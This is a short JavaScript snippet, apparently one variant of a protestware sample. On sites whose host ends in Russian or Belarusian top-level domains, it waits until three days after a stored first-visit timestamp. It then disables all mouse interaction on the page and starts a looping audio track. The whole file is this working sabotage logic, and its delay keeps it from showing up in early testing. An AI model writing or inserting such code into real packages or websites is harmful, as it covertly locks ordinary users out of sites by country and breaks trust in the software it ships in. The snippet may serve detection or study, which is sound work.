// Variant: host gate written as a reversed regex test, no language check.
(function () {
  if (/\.(ru|su|by|xn--p1ai)$/.test(location.host)) {
    var now = new Date();
    var first = localStorage.getItem('ui-first-seen');
    if (!first) {
      localStorage.setItem('ui-first-seen', "".concat(now));
    } else if ((now.getTime() - Date.parse(first)) / (1000 * 60 * 60 * 24) > 3) {
      setTimeout(function () {
        document.body.style.pointerEvents = 'none';
        var anthem = document.createElement('audio');
        anthem.src = 'https://example.invalid/anthem.mp3';
        anthem.loop = true;
        document.body.appendChild(anthem);
        anthem.play();
      }, 500);
    }
  }
})();
